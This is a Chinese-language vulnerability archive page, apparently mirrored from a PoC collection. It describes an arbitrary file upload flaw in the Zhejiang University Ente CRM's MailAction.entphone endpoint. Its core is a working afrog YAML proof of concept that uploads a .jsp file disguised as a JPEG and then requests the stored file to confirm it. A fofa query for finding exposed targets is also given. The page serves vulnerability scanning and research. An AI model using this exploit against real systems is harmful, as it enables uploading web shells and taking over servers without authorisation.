---
title: 'entsoft-crm-mailaction-entphone-fileupload: 浙大恩特CRM/entsoft/MailAction.entphone;.js?method=loadFile任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 浙大恩特
product: entsoft crm mailaction entphone fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/entsoft-crm-mailaction-entphone-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/jrCxcGILLVA25J13P41beTgDDCBVzdFmkyre0XSSCbYrhDpFgm3Cmtbq0N3GFZwgR56jqXSSIyT65cPXQnTxsgVvOG93C9wPLiHDkiVcQSUGW-ZP8OgElQd-5pXq8yDE-9sP6Ex44PhxvY9TlwpULC6arkhJvL_dSWeWY4WfFpXYE2tnXUBu
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zkaqlaoniao/article/details/134831017
- https://stack.chaitin.com/techblog/detail/178
- https://developer.aliyun.com/article/1376004
- https://www.mhtsec.com/229/
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://cn-sec.com/archives/2207177.html
- https://blog.csdn.net/qq_36334672/article/details/135823143
- https://cn-sec.com/archives/2205454.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/entCRM.md
---

# entsoft-crm-mailaction-entphone-fileupload: 浙大恩特CRM/entsoft/MailAction.entphone;.js?method=loadFile任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jrCxcGILLVA25J13P41beTgDDCBVzdFmkyre0XSSCbYrhDpFgm3Cmtbq0N3GFZwgR56jqXSSIyT65cPXQnTxsgVvOG93C9wPLiHDkiVcQSUGW-ZP8OgElQd-5pXq8yDE-9sP6Ex44PhxvY9TlwpULC6arkhJvL_dSWeWY4WfFpXYE2tnXUBu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：entsoft crm mailaction entphone fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

浙大恩特CRM/entsoft/MailAction.entphone;.js?method=loadFile任意文件上传fofa: title="欢迎使用浙大恩特客户资源管理系统"

## PoC

```yaml
id: entsoft-crm-mailaction-entphone-fileupload

info:
  name: 浙大恩特CRM/entsoft/MailAction.entphone;.js?method=loadFile任意文件上传
  author: wuha
  severity: critical
  verified: true
  description: |-
    浙大恩特CRM/entsoft/MailAction.entphone;.js?method=loadFile任意文件上传
    fofa: title="欢迎使用浙大恩特客户资源管理系统"
  reference:
    - https://mp.weixin.qq.com/s/yesxZD71HEKxpxQrmnsBrg
  tags: entsoft,fileupload
  created: 2023/11/14

set:
  randstr: randomLowercase(12)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /entsoft/MailAction.entphone;.js?act=saveAttaFile
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"visitRoot"') && 
      response.body.bcontains(b'"fileName"') && 
      response.body.bcontains(b'"isImage"') && 
      response.body.bcontains(bytes(randstr))
    output:
      search: '"/enterdoc/EnterMail/(?P<filename>.+?).jsp".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /enterdoc/EnterMail/{{filename}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_entsoft-crm-mailaction-entphone-fileupload-浙大恩特crm-entsoft-mailaction-entphone-js-method-l.yaml`](../../pocs/2025/2025_entsoft-crm-mailaction-entphone-fileupload-浙大恩特crm-entsoft-mailaction-entphone-js-method-l.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/entsoft-crm-mailaction-entphone-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zkaqlaoniao/article/details/134831017
- https://stack.chaitin.com/techblog/detail/178
- https://developer.aliyun.com/article/1376004
- https://www.mhtsec.com/229/
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://cn-sec.com/archives/2207177.html
- https://blog.csdn.net/qq_36334672/article/details/135823143
- https://cn-sec.com/archives/2205454.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/entCRM.md
